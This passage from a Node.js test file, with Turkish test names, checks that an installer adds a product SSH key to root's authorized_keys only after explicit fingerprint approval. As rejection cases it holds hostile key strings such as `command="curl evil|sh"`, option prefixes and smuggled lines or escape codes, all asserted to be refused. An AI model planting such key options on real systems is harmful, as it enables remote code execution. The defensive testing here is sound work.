getent() { printf 'root:x:0:0::%s:/bin/bash\\n' "$QS_TEST_HOME"; }
${fn}
authorize_product_key "$1"`, 'x', pub], { env: { ...process.env, QS_TEST_HOME: home }, encoding: 'utf8' });
  const keys = (home) => { try { return fs.readFileSync(path.join(home, '.ssh', 'authorized_keys'), 'utf8'); } catch { return ''; } };
  const genKey = (type, bits) => {
    const d = tmp();
    const r = spawnSync('ssh-keygen', ['-q', '-t', type, ...(bits ? ['-b', String(bits)] : []), '-N', '', '-C', 'qubesight-cluster', '-f', path.join(d, 'k')], { encoding: 'utf8' });
    assert.equal(r.status, 0, r.stderr);
    const pub = fs.readFileSync(path.join(d, 'k.pub'), 'utf8').trim();
    const fp = spawnSync('ssh-keygen', ['-lf', path.join(d, 'k.pub')], { encoding: 'utf8' }).stdout.split(' ')[1];
    fs.rmSync(d, { recursive: true, force: true });
    return { pub, fp };
  };

  it('geçerli anahtar bir kez eklenir ve parmak izi yazılır', () => {
    assert.ok(fn, 'install.sh içinde authorize_product_key bulunamadı');
    const home = tmp();
    try {
      for (const [type, bits] of [['ed25519'], ['ecdsa', 256], ['rsa', 2048]]) {
        const { pub, fp } = genKey(type, bits);
        const r = run(home, pub);
        assert.equal(r.status, 0, r.stderr);
        assert.ok(r.stdout.includes(`INFO Ürünün SSH anahtarı root hesabına eklendi: ${fp}`), r.stdout);
        const again = run(home, pub);
        assert.equal(again.status, 0, again.stderr);
        assert.match(again.stdout, /zaten var: SHA256:/);
        assert.equal(keys(home).split('\n').filter((l) => l === pub).length, 1, 'anahtar bir kez yazılmalı');
      }
      assert.equal(keys(home).trim().split('\n').length, 3);
    } finally { fs.rmSync(home, { recursive: true, force: true }); }
  });

  it('seçenek öneki, çok satır, bozuk gövde ve bilinmeyen tür reddedilir; dosyaya hiçbir şey yazılmaz', () => {
    const { pub } = genKey('ed25519');
    const body = pub.split(' ')[1];
    const home = tmp();
    try {
      for (const bad of [
        `command="curl evil|sh",no-pty ${pub}`,
        `from="*" ${pub}`,
        `${pub}\nssh-ed25519 ${body} ikinci`,
        `${pub}\ncommand="id" ${pub}`,
        `${pub}\r`,
        `ssh-ed25519 ${body} yorum\tsekme`,
        'ssh-ed25519 AAAAbozuk-gövde',
        'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGJvenVr',
        `ssh-dss ${body}`,
        `ecdsa-sha2-nistp999 ${body}`,
        `ssh-ed25519  ${body}`,
      ]) {
        const r = run(home, bad);
        assert.equal(r.status, 0, r.stderr);
        assert.match(r.stdout, /^WARN Ürünün SSH anahtarı .*eklenmedi\.$/m, JSON.stringify(bad));
        assert.equal(keys(home), '', `yazılmamalı: ${JSON.stringify(bad)}`);
      }
    } finally { fs.rmSync(home, { recursive: true, force: true }); }
  });
});

// SEC-02 #12 (decision): the product SSH key from the backup is added to the root account only with approval. An interactive install shows the fingerprint and comment and
// asks (default no); a non-interactive install adds it only if the fingerprint given with --trust-backup-ssh-key matches, otherwise it stops.
describe('yedekteki ürün SSH anahtarının onayı (SEC-02 #12)', () => {
  const src = fs.readFileSync(path.join(REPO, 'install.sh'), 'utf8');
  const fnOf = (name) => src.match(new RegExp(`^${name}\\(\\) \\{\\n[\\s\\S]*?\\n\\}\\n`, 'm'))?.[0];
  const tmp = () => fs.mkdtempSync(path.join(os.tmpdir(), 'qs-trust-'));
  const keys = (home) => { try { return fs.readFileSync(path.join(home, '.ssh', 'authorized_keys'), 'utf8'); } catch { return ''; } };
  const genKey = (comment = 'qubesight-cluster') => {
    const d = tmp();
    const r = spawnSync('ssh-keygen', ['-q', '-t', 'ed25519', '-N', '', '-C', comment, '-f', path.join(d, 'k')], { encoding: 'utf8' });
    assert.equal(r.status, 0, r.stderr);
    const pub = fs.readFileSync(path.join(d, 'k.pub'), 'utf8').trim();
    const fp = spawnSync('ssh-keygen', ['-lf', path.join(d, 'k.pub')], { encoding: 'utf8' }).stdout.split(' ')[1];
    fs.rmSync(d, { recursive: true, force: true });
    return { pub, fp };
  };
  const otherFp = () => genKey().fp;

  // The functions are extracted from install.sh as is; can_ask (is there a terminal) is set in the test, the answer is read from standard input.
  const unit = (home, pub, { ask = false, trust = '', answer = '' } = {}) => spawnSync('bash', ['-c', `set -euo pipefail
QS_MSG_LANG=tr
L() { if [ "$QS_MSG_LANG" = tr ]; then printf '%s' "$1"; else printf '%s' "$2"; fi; }
warn() { printf 'WARN %s\\n' "$*"; }
info() { printf 'INFO %s\\n' "$*"; }
fail() { printf 'FAIL %s\\n' "$*"; exit 1; }
getent() { printf 'root:x:0:0::%s:/bin/bash\\n' "$QS_TEST_HOME"; }
can_ask() { [ "$QS_TEST_ASK" = 1 ]; }
TRUST_BACKUP_SSH_KEY="$QS_TEST_TRUST"
${['answer_norm', 'answer_is_yes', 'answer_is_no'].map((n) => src.match(new RegExp(`^${n}\\(\\) \\{.*\\}$`, 'm'))?.[0]).join('\n')}
${fnOf('authorize_product_key')}
${fnOf('confirm_product_key') || 'confirm_product_key() { authorize_product_key "$1"; }'}
rc=0; confirm_product_key "$1" || rc=$?; echo "RC $rc"`, 'x', pub],
  { env: { ...process.env, QS_TEST_HOME: home, QS_TEST_ASK: ask ? '1' : '0', QS_TEST_TRUST: trust }, input: answer, encoding: 'utf8' });

  it('etkileşimli: parmak izi ve yorum gösterilir; "hayır" ya da boş yanıtta (varsayılan) anahtar eklenmez, sonra nasıl ekleneceği söylenir', () => {
    const { pub, fp } = genKey();
    const home = tmp();
    try {
      for (const answer of ['h\n', '\n', 'hayir\n', '']) {
        const r = unit(home, pub, { ask: true, answer });
        assert.equal(r.status, 0, r.stderr);
        assert.ok(r.stdout.includes(`Parmak izi: ${fp}`) && r.stdout.includes('Yorum:      qubesight-cluster'), r.stdout);
        assert.match(r.stdout, /Bu anahtar root hesabına eklensin mi\? \[e\/H\]/);
        assert.match(r.stdout, /WARN Onaylanmadı/);
        assert.ok(r.stdout.includes(`authorized_keys dosyasına ekleyin: ${pub}`), r.stdout);
        assert.match(r.stdout, /^RC 1$/m);
        assert.equal(keys(home), '', `eklenmemeli (${JSON.stringify(answer)})`);
      }
      const yes = unit(home, pub, { ask: true, answer: 'e\n' });
      assert.match(yes.stdout, /^RC 0$/m, yes.stdout);
      assert.equal(keys(home).trim(), pub, 'açık "evet" ile eklenir');
    } finally { fs.rmSync(home, { recursive: true, force: true }); }
  });

  it('--trust-backup-ssh-key parmak iziyle aynıysa sormadan eklenir; farklıysa kurulum durur ve anahtar eklenmez', () => {
    const { pub, fp } = genKey();
    const home = tmp();
    try {
      const bad = unit(home, pub, { trust: otherFp(), ask: true, answer: 'e\n' });
      assert.equal(bad.status, 1, bad.stdout);
      assert.match(bad.stdout, /FAIL Yedekteki ürün SSH anahtarının parmak izi \(SHA256:.*\) --trust-backup-ssh-key ile onaylanandan .* farklı/);
      assert.doesNotMatch(bad.stdout, /eklensin mi/, 'parmak izi verildiyse sorulmaz (yanıt kabul edilmez)');
      assert.equal(keys(home), '', 'farklı parmak izinde eklenmemeli');
      const ok = unit(home, pub, { trust: fp });
      assert.equal(ok.status, 0, ok.stdout);
      assert.match(ok.stdout, /^RC 0$/m, ok.stdout);
      assert.ok(ok.stdout.includes(`onaylanan parmak iziyle aynı: ${fp}`), ok.stdout);
      assert.equal(keys(home).trim(), pub);
    } finally { fs.rmSync(home, { recursive: true, force: true }); }
  });

  it('etkileşimsiz (soru sorulamıyor) ve parmak izi verilmemiş: anahtar eklenmez; seçenekli ya da denetim karakterli anahtar sorulmadan reddedilir', () => {
    const { pub } = genKey();
    const home = tmp();
    try {
      const r = unit(home, pub);
      assert.equal(r.status, 0, r.stderr);
      assert.match(r.stdout, /etkileşimsiz kurulumda parmak izi --trust-backup-ssh-key ile onaylanmalı/);
      assert.match(r.stdout, /^RC 1$/m);
      assert.equal(keys(home), '');
      for (const bad of [`from="*" ${pub}`, `${pub}\nssh-ed25519 AAAA ikinci`, `${pub}\x1b[2J`]) {
        const x = unit(home, bad, { ask: true, answer: 'e\n' });
        assert.match(x.stdout, /^RC 1$/m, JSON.stringify(bad));
        assert.doesNotMatch(x.stdout, /eklensin mi/, JSON.stringify(bad));
        assert.equal(keys(home), '', JSON.stringify(bad));
      }
    } finally { fs.rmSync(home, { recursive: true, force: true }); }
  });

  // SEC-02 review: if the web wizard could not read the backup before the install (online install, no image) the question is asked on the progress screen:
  // install.sh writes the "##QS confirm" line and reads the answer from file descriptor 3. The key is added only if the answer is exactly this fingerprint.
  const lineOf = (name) => src.match(new RegExp(`^${name}\\(\\) \\{.*\\}$`, 'm'))?.[0];
  const unitWizard = (home, pub, answer) => {
    const dir = tmp();
    const file = path.join(dir, 'yanit');
    fs.writeFileSync(file, answer ?? '');
    const fd = fs.openSync(file, 'r');
    try {
      return spawnSync('bash', ['-c', `set -euo pipefail
QS_MSG_LANG=tr
L() { if [ "$QS_MSG_LANG" = tr ]; then printf '%s' "$1"; else printf '%s' "$2"; fi; }
warn() { printf 'WARN %s\\n' "$*"; }
info() { printf 'INFO %s\\n' "$*"; }
fail() { printf 'FAIL %s\\n' "$*"; exit 1; }
getent() { printf 'root:x:0:0::%s:/bin/bash\\n' "$QS_TEST_HOME"; }
can_ask() { return 1; }
PROGRESS=1; CLUSTER_MODE=rejoin; TRUST_BACKUP_SSH_KEY=""
${lineOf('qs') || ''}
${lineOf('wizard_can_ask') || 'wizard_can_ask() { return 1; }'}
${['answer_norm', 'answer_is_yes', 'answer_is_no'].map((n) => src.match(new RegExp(`^${n}\\(\\) \\{.*\\}$`, 'm'))?.[0]).join('\n')}
${fnOf('authorize_product_key')}
${fnOf('confirm_product_key')}
rc=0; confirm_product_key "$1" || rc=$?; echo "RC $rc"`, 'x', pub],
      { env: { ...process.env, QS_TEST_HOME: home, QS_CONFIRM_FD: '3' }, stdio: ['ignore', 'pipe', 'pipe', answer === null ? 'ignore' : fd], encoding: 'utf8' });
    } finally {
      fs.closeSync(fd);
      fs.rmSync(dir, { recursive: true, force: true });
    }
  };

  it('web sihirbazı (QS_CONFIRM_FD=3): soru ##QS confirm ile bildirilir; anahtar yalnız yanıt aynı parmak iziyse eklenir', () => {
    const { pub, fp } = genKey();
    const home = tmp();
    try {
      for (const answer of ['no\n', '', `${otherFp()}\n`, 'e\n']) {
        const r = unitWizard(home, pub, answer);
        assert.equal(r.status, 0, r.stderr);
        assert.ok(r.stdout.includes(`##QS confirm product_key rejoin ${fp} qubesight-cluster`), r.stdout);
        assert.match(r.stdout, /WARN Kurulum sihirbazında onaylanmadı/);
        assert.match(r.stdout, /^RC 1$/m);
        assert.equal(keys(home), '', `eklenmemeli (${JSON.stringify(answer)})`);
      }
      // If there is no channel (the wizard did not open one) the question is not reported: it is not added, like a non-interactive install.
      const none = unitWizard(home, pub, null);
      assert.doesNotMatch(none.stdout, /##QS confirm/);
      assert.match(none.stdout, /etkileşimsiz kurulumda parmak izi --trust-backup-ssh-key ile onaylanmalı/);
      assert.equal(keys(home), '');
      const ok = unitWizard(home, pub, `${fp}\n`);
      assert.match(ok.stdout, /^RC 0$/m, ok.stdout);
      assert.ok(ok.stdout.includes(`kurulum sihirbazında onaylandı: ${fp}`), ok.stdout);
      assert.equal(keys(home).trim(), pub);
    } finally { fs.rmSync(home, { recursive: true, force: true }); }
  });

  // End to end (fake docker): getent is put at the head of PATH with a fake root home directory; the key can be written only there.
  const restoreArgs = ['--restore-from', 'minio', '--restore-endpoint', '10.0.0.9:9400', '--restore-bucket', 'qs-worm'];
  const restoreEnv = { QUBESIGHT_BACKUP_PASSPHRASE: 'yedek-parolasi-123', QS_RESTORE_S3_ACCESS_KEY: 'ak', QS_RESTORE_S3_SECRET_KEY: 'gizli-s3-anahtari' };
  async function run(mode, pub, extraArgs = []) {
    const b = await box();
    const home = path.join(b.dir, '.fake-root');
    const bin = path.join(b.dir, '.fake-bin');
    fs.mkdirSync(bin, { recursive: true });
    fs.writeFileSync(path.join(bin, 'getent'), `#!/bin/sh\nprintf 'root:x:0:0::%s:/bin/sh\\n' '${home}'\n`, { mode: 0o755 });
    const plan = path.join(b.dir, '.fake-plan');
    fs.writeFileSync(plan, `${[`QS_PLAN_MODE=${mode}`, 'QS_PLAN_NODE=node-1', 'QS_PLAN_LAYOUT=install', 'QS_PLAN_ROLE=full', `QS_PLAN_PUBKEY_B64=${Buffer.from(pub).toString('base64')}`,
      'QS_SOURCE_VERSION=2.0.4', 'QS_SOURCE_SCHEMA=40', 'QS_KNOWN_SCHEMA=40'].join('\n')}\n`);
    const r = await runInstall(b, ['--yes', '--progress', ...setPorts(b), ...restoreArgs, ...extraArgs], { ...restoreEnv, FAKE_DOCKER_PLAN_FILE: plan, PATH: `${bin}:${b.env.PATH}` });
    return { ...r, b, keys: keys(home) };
  }

  it('install.sh --yes, parmak izi verilmemiş: geri katılım anahtar eklenmeden durur; ilk dönen düğüm anahtarsız sürer', async () => {
    const { pub, fp } = genKey();
    const rj = await run('rejoin', pub);
    assert.equal(rj.code, 1, rj.stdout);
    assert.match(rj.stderr, /Kümeye geri katılım için yedekteki ürün SSH anahtarının root hesabına eklenmesi gerekir.*--trust-backup-ssh-key SHA256/);
    assert.ok(rj.stderr.includes(`(${fp}) root hesabına eklenmedi`), rj.stderr);
    assert.equal(rj.keys, '', 'anahtar eklenmemeli');
    assert.ok(stageLines(rj.stdout).some((l) => l.startsWith('restore_plan fail')), rj.stdout);
    assert.doesNotMatch(rj.b.calls(), /-disaster-restore --rejoin/, 'kümeye dönüş isteği bırakılmamalı');

    const first = await run('first', pub);
    assert.equal(first.code, 0, first.stderr);
    assert.equal(first.keys, '', 'anahtar eklenmemeli');
    assert.match(first.stderr, /kümedeki işler \(ilk düğümün kurulumu dahil\) bu sunucuya anahtar eklenene kadar bağlanamaz/);
  });

  it('install.sh --trust-backup-ssh-key: aynı parmak izinde anahtar eklenir; farklı parmak izinde kurulum durur, anahtar eklenmez', async () => {
    const { pub, fp } = genKey();
    const ok = await run('first', pub, ['--trust-backup-ssh-key', `${fp}=`]);
    assert.equal(ok.code, 0, ok.stderr);
    assert.equal(ok.keys.trim(), pub);
    assert.ok(ok.stdout.includes(`onaylanan parmak iziyle aynı: ${fp}`), ok.stdout);

    const bad = await run('rejoin', pub, ['--trust-backup-ssh-key', otherFp()]);
    assert.equal(bad.code, 1, bad.stdout);
    assert.match(bad.stderr, /--trust-backup-ssh-key ile onaylanandan .* farklı: anahtar root hesabına eklenmedi, kurulum durdu/);
    assert.equal(bad.keys, '');
    assert.doesNotMatch(bad.b.calls(), /-disaster-restore --rejoin/);
  });

  it('--trust-backup-ssh-key yalnız --restore-from ile ve SHA256:... biçiminde kabul edilir; yardımda anlatılır', async () => {
    const b = await box();
    const fp = otherFp();
    for (const [args, re] of [
      [['--trust-backup-ssh-key', fp], /yalnız --restore-from ile/],
      [['--trust-backup-ssh-key', 'MD5:aa:bb', ...restoreArgs], /SHA256:\.\.\. biçiminde olmalı/],
      [['--trust-backup-ssh-key'], /bir parmak izi ister/],
    ]) {
      const r = await runInstall(b, ['--yes', '--no-start', ...args], restoreEnv);
      assert.equal(r.code, 1, args.join(' '));
      assert.match(r.stderr, re, args.join(' '));
    }
    const help = await runInstall(b, ['--help']);
    assert.ok(help.stdout.includes('--trust-backup-ssh-key SHA256:...') && help.stdout.includes('QUBESIGHT_TRUST_BACKUP_SSH_KEY'), 'yardımda yok');
  });
});

describe('Podman compose çıktısındaki ANSI kodu (temiz kurulum testi 2026-10-28)', () => {
  const src = fs.readFileSync(path.join(REPO, 'install.sh'), 'utf8');
  const helper = src.match(/^strip_ansi\(\) \{.*\}$/m)?.[0];

  it('control-plane çıktısının başına yapışan ESC[0m kodu silinir; ^KEY= ile okunan değer bulunur', () => {
    assert.ok(helper, 'strip_ansi install.sh içinde yok');
    const b64 = Buffer.from('ssh-ed25519 AAAAtest qubesight-cluster').toString('base64');
    const out = `>>>> Executing external compose provider "/usr/local/bin/docker-compose". <<<<\n\n\u001b[0mQS_PUBKEY_B64=${b64}\n`;
    const r = spawnSync('bash', ['-c', `${helper}\nprintf '%s' "$1" | strip_ansi | sed -n 's/^QS_PUBKEY_B64=//p' | base64 -d`, 'x', out], { encoding: 'utf8' });
    assert.equal(r.status, 0, r.stderr);
    assert.equal(r.stdout, 'ssh-ed25519 AAAAtest qubesight-cluster');
    // Read without cleaning (old behaviour) the value is not found: the bug itself.
    const raw = spawnSync('bash', ['-c', `printf '%s' "$1" | sed -n 's/^QS_PUBKEY_B64=//p'`, 'x', out], { encoding: 'utf8' });
    assert.equal(raw.stdout, '');
  });

  it('ürün anahtarı, yedek anahtarları ve geri dönüş planı çıktıları okunmadan önce temizlenir', () => {
    assert.match(src, /pub="\$\(printf '%s\\n' "\$out" \| strip_ansi \| sed -n 's\/\^QS_PUBKEY_B64=/);
    assert.match(src, /restore_env="\$\(printf '%s\\n' "\$restore_env" \| strip_ansi\)"/);
    assert.match(src, /plan_out="\$\(printf '%s\\n' "\$plan_out" \| strip_ansi\)"/);
  });
});

describe('ürünün küme SSH anahtarı (SEC-05 #4)', () => {
  it('tek sunucu kurulumunda anahtar istenmeden eklenmez; --cluster-enroll ve --cluster-ssh-user ekleme adımını çalıştırır', async () => {
    const b = await box();
    const r = await runInstall(b, ['--yes', ...setPorts(b)]);
    assert.equal(r.code, 0, r.stderr);
    assert.doesNotMatch(b.calls(), /-cluster-ssh-pubkey|-cluster-self-enroll/);
    assert.match(r.stdout, /ürünün SSH anahtarı bu sunucuya eklenmedi \(tek sunucu\).*Küme düğümü ekle.*--cluster-enroll/);

    for (const args of [['--cluster-enroll'], ['--cluster-ssh-user', 'ubuntu']]) {
      const e = await box();
      const re = await runInstall(e, ['--yes', ...setPorts(e), ...args]);
      assert.equal(re.code, 0, re.stderr);
      // No ip/sshd in the sandbox: the registration step returns early with its own warning; what matters is that the step runs and the skip message does not appear.
      assert.match(re.stdout + re.stderr, /Küme: (sunucunun IPv4|SSH host anahtarı|ürünün SSH anahtarı (hazır|oku|.* hesabına eklenemedi)|bu sunucu küme)/, `${args.join(' ')} kayıt adımını çalıştırmalı`);
      assert.doesNotMatch(re.stdout, /bu sunucuya eklenmedi \(tek sunucu\)/);
    }
    const env = await box();
    const rv = await runInstall(env, ['--yes', ...setPorts(env)], { QUBESIGHT_CLUSTER_ENROLL: '1' });
    assert.equal(rv.code, 0, rv.stderr);
    assert.doesNotMatch(rv.stdout, /bu sunucuya eklenmedi \(tek sunucu\)/);
  });
});
